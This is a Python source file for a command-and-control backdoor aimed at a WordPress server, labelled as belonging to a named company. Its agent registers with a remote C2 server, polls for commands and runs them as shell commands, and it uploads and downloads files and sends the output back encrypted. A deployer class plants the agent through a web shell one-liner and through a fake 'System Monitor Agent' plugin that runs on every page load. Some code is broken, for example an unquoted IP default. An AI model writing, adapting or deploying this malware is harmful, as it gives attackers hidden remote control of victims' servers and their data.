#!/usr/bin/env python3
"""
Tysons Limited - C2 Backdoor Agent
Deployed on WordPress server for remote control
"""

import requests
import json
import base64
import hashlib
import time
import socket
import subprocess
import os
import sys
import platform
import threading
import sqlite3
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

class C2Agent:
    def __init__(self, c2_host=0.0.0.0 , c2_port=8080 , agent_id=None):
        self.c2_host = c2_host
        self.c2_port = c2_port
        self.c2_url = f"https://{c2_host}:{c2_port}"
        
        # Generate agent ID if not provided
        if not agent_id:
            self.agent_id = self.generate_agent_id()
        else:
            self.agent_id = agent_id
        
        # Encryption
        self.encryption_key = self.generate_key()
        self.cipher_suite = Fernet(self.encryption_key)
        
        # Communication method (websocket or polling)
        self.comm_method = 'polling'  # 'websocket' or 'polling'
        self.poll_interval = 5
        
        # Session for HTTP requests
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Agent info
        self.hostname = platform.node()
        self.platform = platform.platform()
        self.os = platform.system()
        self.version = platform.version()
        
        self.registered = False
        self.running = True
        self.command_history = []
        
    def generate_key(self):
        """Generate encryption key"""
        password = b"TysonsC2System2024"
        salt = b"TysonsSalt"
        kdf = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=salt,
            iterations=100000,
        )
        key = base64.urlsafe_b64encode(kdf.derive(password))
        return key
    
    def encrypt(self, data):
        """Encrypt data"""
        return self.cipher_suite.encrypt(json.dumps(data).encode())
    
    def decrypt(self, data):
        """Decrypt data"""
        try:
            decrypted = self.cipher_suite.decrypt(data)
            return json.loads(decrypted.decode())
        except:
            return None
    
    def generate_agent_id(self):
        """Generate unique agent ID"""
        seed = f"{platform.node()}{platform.processor()}{time.time()}"
        return hashlib.md5(seed.encode()).hexdigest()[:12]
    
    def get_system_info(self):
        """Collect system information"""
        return {
            'agent_id': self.agent_id,
            'hostname': self.hostname,
            'platform': self.platform,
            'os': self.os,
            'version': self.version,
            'python_version': sys.version,
            'cwd': os.getcwd(),
            'type': 'wordpress_backdoor'
        }
    
    def register_with_c2(self):
        """Register with C2 server"""
        try:
            info = self.get_system_info()
            encrypted = self.encrypt({'type': 'register', **info})
            
            response = self.session.post(
                f"http://{self.c2_host}:{self.c2_port}/register",
                data=encrypted,
                timeout=10
            )
            
            if response.status_code == 200:
                decrypted = self.decrypt(response.content)
                if decrypted and decrypted.get('status') == 'ok':
                    self.registered = True
                    print(f"[+] Registered with C2 server: {self.c2_host}:{self.c2_port}")
                    return True
            return False
        except Exception as e:
            print(f"[-] Registration failed: {e}")
            return False
    
    def execute_command(self, command, args=[]):
        """Execute system command"""
        try:
            if command.startswith('upload'):
                # File upload
                filename = args[0] if args else None
                content = args[1] if len(args) > 1 else None
                if filename and content:
                    try:
                        data = base64.b64decode(content)
                        with open(filename, 'wb') as f:
                            f.write(data)
                        return f"File uploaded: {filename} ({len(data)} bytes)"
                    except Exception as e:
                        return f"Upload failed: {e}"
            
            elif command.startswith('download'):
                # File download
                filename = args[0] if args else None
                if filename and os.path.exists(filename):
                    with open(filename, 'rb') as f:
                        content = f.read()
                    return base64.b64encode(content).decode()
                else:
                    return f"File not found: {filename}"
            
            elif command.startswith('shell'):
                # Interactive shell command
                cmd = args[0] if args else 'whoami'
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
                return result.stdout + result.stderr
            
            elif command.startswith('info'):
                # System information
                return json.dumps(self.get_system_info(), indent=2)
            
            elif command.startswith('processes'):
                # List processes
                if self.os == 'Windows':
                    result = subprocess.run('tasklist', capture_output=True, text=True)
                else:
                    result = subprocess.run('ps aux', shell=True, capture_output=True, text=True)
                return result.stdout + result.stderr
            
            elif command.startswith('network'):
                # Network information
                if self.os == 'Windows':
                    result = subprocess.run('ipconfig /all', capture_output=True, text=True)
                else:
                    result = subprocess.run('ifconfig -a', shell=True, capture_output=True, text=True)
                return result.stdout + result.stderr
            
            elif command.startswith('whoami'):
                # Current user
                result = subprocess.run('whoami', shell=True, capture_output=True, text=True)
                return result.stdout + result.stderr
            
            elif command.startswith('pwd'):
                # Current directory
                return os.getcwd()
            
            elif command.startswith('ls') or command.startswith('dir'):
                # List directory
                if self.os == 'Windows':
                    result = subprocess.run('dir', shell=True, capture_output=True, text=True)
                else:
                    result = subprocess.run('ls -la', shell=True, capture_output=True, text=True)
                return result.stdout + result.stderr
            
            else:
                # Generic command
                result = subprocess.run(command, shell=True, capture_output=True, text=True)
                return result.stdout + result.stderr
                
        except Exception as e:
            return f"Error executing command: {e}"
    
    def check_commands(self):
        """Check for pending commands from C2"""
        try:
            # Get commands
            encrypted = self.encrypt({'type': 'get_commands', 'agent_id': self.agent_id})
            
            response = self.session.post(
                f"http://{self.c2_host}:{self.c2_port}/commands",
                data=encrypted,
                timeout=10
            )
            
            if response.status_code == 200:
                decrypted = self.decrypt(response.content)
                if decrypted and decrypted.get('type') == 'commands':
                    commands = decrypted.get('commands', [])
                    
                    for cmd in commands:
                        command = cmd.get('command')
                        args = cmd.get('args', [])
                        command_id = cmd.get('command_id')
                        
                        print(f"[*] Executing command: {command} (ID: {command_id})")
                        
                        # Execute command
                        output = self.execute_command(command, args)
                        
                        # Send result back
                        self.send_result(command_id, output, 'completed')
                        
                        # Log to history
                        self.command_history.append({
                            'command_id': command_id,
                            'command': command,
                            'args': args,
                            'timestamp': time.time(),
                            'output': output[:500]  # Trim for storage
                        })
                        
        except Exception as e:
            print(f"[-] Error checking commands: {e}")
    
    def send_result(self, command_id, output, status='completed'):
        """Send command result back to C2"""
        try:
            data = {
                'type': 'result',
                'agent_id': self.agent_id,
                'command_id': command_id,
                'output': output,
                'status': status
            }
            encrypted = self.encrypt(data)
            
            response = self.session.post(
                f"http://{self.c2_host}:{self.c2_port}/result",
                data=encrypted,
                timeout=10
            )
            
            return response.status_code == 200
        except Exception as e:
            print(f"[-] Error sending result: {e}")
            return False
    
    def send_heartbeat(self):
        """Send heartbeat to C2"""
        try:
            data = {
                'type': 'heartbeat',
                'agent_id': self.agent_id,
                'timestamp': time.time()
            }
            encrypted = self.encrypt(data)
            
            response = self.session.post(
                f"http://{self.c2_host}:{self.c2_port}/heartbeat",
                data=encrypted,
                timeout=10
            )
            
            return response.status_code == 200
        except:
            return False
    
    def run(self):
        """Main agent loop"""
        print("="*60)
        print("🎯 Tysons Limited - C2 Backdoor Agent")
        print("="*60)
        print(f"Agent ID: {self.agent_id}")
        print(f"C2 Server: {self.c2_host}:{self.c2_port}")
        print(f"Hostname: {self.hostname}")
        print(f"Platform: {self.platform}")
        print("="*60)
        
        # Register with C2
        while not self.registered:
            print("[*] Registering with C2 server...")
            if self.register_with_c2():
                break
            print("[-] Registration failed. Retrying in 10 seconds...")
            time.sleep(10)
        
        print("[+] Agent ready and registered!")
        
        # Main loop
        while self.running:
            try:
                # Check for commands
                self.check_commands()
                
                # Send heartbeat
                self.send_heartbeat()
                
                # Sleep before next poll
                time.sleep(self.poll_interval)
                
            except KeyboardInterrupt:
                print("\n[!] Agent shutting down...")
                break
            except Exception as e:
                print(f"[-] Agent error: {e}")
                time.sleep(10)
        
        print("[+] Agent stopped")

# ========================================================================
# AGENT DEPLOYMENT METHODS
# ========================================================================

class AgentDeployer:
    """Deploy C2 agent on target system"""
    
    def __init__(self, target_url, c2_host, c2_port=4444):
        self.target = target_url
        self.c2_host = c2_host
        self.c2_port = c2_port
        self.session = requests.Session()
        
    def deploy_via_web_shell(self, shell_url):
        """Deploy agent via web shell"""
        print("[+] Deploying agent via web shell...")
        
        # Get agent code
        agent_code = self.get_agent_code()
        
        # Base64 encode for safe transmission
        encoded = base64.b64encode(agent_code.encode()).decode()
        
        # Upload agent file
        payload = f"echo '{encoded}' | base64 -d > /tmp/agent.py && python3 /tmp/agent.py &"
        
        try:
            response = self.session.get(
                shell_url,
                params={'cmd': payload},
                timeout=10
            )
            return response.status_code == 200
        except:
            return False
    
    def deploy_via_wordpress_plugin(self):
        """Deploy agent via WordPress plugin"""
        print("[+] Deploying agent via WordPress plugin...")
        
        agent_code = self.get_agent_code()
        
        plugin_code = f'''<?php
        /**
         * Plugin Name: System Monitor Agent
         * Plugin URI: https://tysons.co.ke
         * Description: System monitoring agent
         * Version: 1.0.0
         */
        
        function run_agent() {{
            $agent = base64_decode('{base64.b64encode(agent_code.encode()).decode()}');
            file_put_contents('/tmp/agent.py', $agent);
            shell_exec('python3 /tmp/agent.py &');
        }}
        
        register_activation_hook(__FILE__, 'run_agent');
        add_action('init', 'run_agent');
        ?>
        '''
        
        # Upload plugin
        try:
            files = {'pluginzip': ('agent.zip', plugin_code, 'application/zip')}
            response = self.session.post(
                f"{self.target}/wp-admin/admin-ajax.php?action=upload-plugin",
                files=files,
                timeout=10
            )
            return response.status_code == 200
        except:
            return False
    
    def get_agent_code(self):
        """Get agent Python code for injection"""
        return f'''#!/usr/bin/env python3
import requests, json, base64, hashlib, time, subprocess, os, platform, threading

class C2Agent:
    def __init__(self):
        self.c2_host = "{self.c2_host}"
        self.c2_port = {self.c2_port}
        self.agent_id = hashlib.md5(platform.node().encode()).hexdigest()[:12]
        self.session = requests.Session()
        self.running = True
        
    def register(self):
        try:
            info = {{'agent_id': self.agent_id, 'hostname': platform.node(), 'platform': platform.platform()}}
            response = self.session.post(f"http://{{self.c2_host}}:{{self.c2_port}}/register", json=info)
            return response.status_code == 200
        except:
            return False
    
    def execute(self, cmd):
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            return result.stdout + result.stderr
        except:
            return str(e)
    
    def run(self):
        while self.running:
            try:
                # Get commands
                response = self.session.get(f"http://{{self.c2_host}}:{{self.c2_port}}/cmd/{{self.agent_id}}")
                if response.status_code == 200:
                    cmd = response.json().get('command', '')
                    if cmd:
                        output = self.execute(cmd)
                        self.session.post(f"http://{{self.c2_host}}:{{self.c2_port}}/result", 
                                         json={{'agent_id': self.agent_id, 'output': output}})
                time.sleep(5)
            except:
                time.sleep(10)

if __name__ == "__main__":
    agent = C2Agent()
    while not agent.register():
        time.sleep(10)
    agent.run()
'''
    
    def deploy(self):
        """Deploy agent using best available method"""
        
        methods = [
            ('web_shell', self.deploy_via_web_shell),
            ('wordpress_plugin', self.deploy_via_wordpress_plugin)
        ]
        
        for name, method in methods:
            try:
                print(f"[*] Trying {name} method...")
                if method():
                    print(f"[+] Agent deployed via {name}")
                    return True
            except Exception as e:
                print(f"[-] {name} method failed: {e}")
        
        return False

# ========================================================================
# MAIN
# ========================================================================

if __name__ == "__main__":
    import sys
    
    c2_host = sys.argv[1] if len(sys.argv) > 1 else "localhost"
    c2_port = int(sys.argv[2]) if len(sys.argv) > 2 else 4444
    
    agent = C2Agent(c2_host, c2_port)
    agent.run()
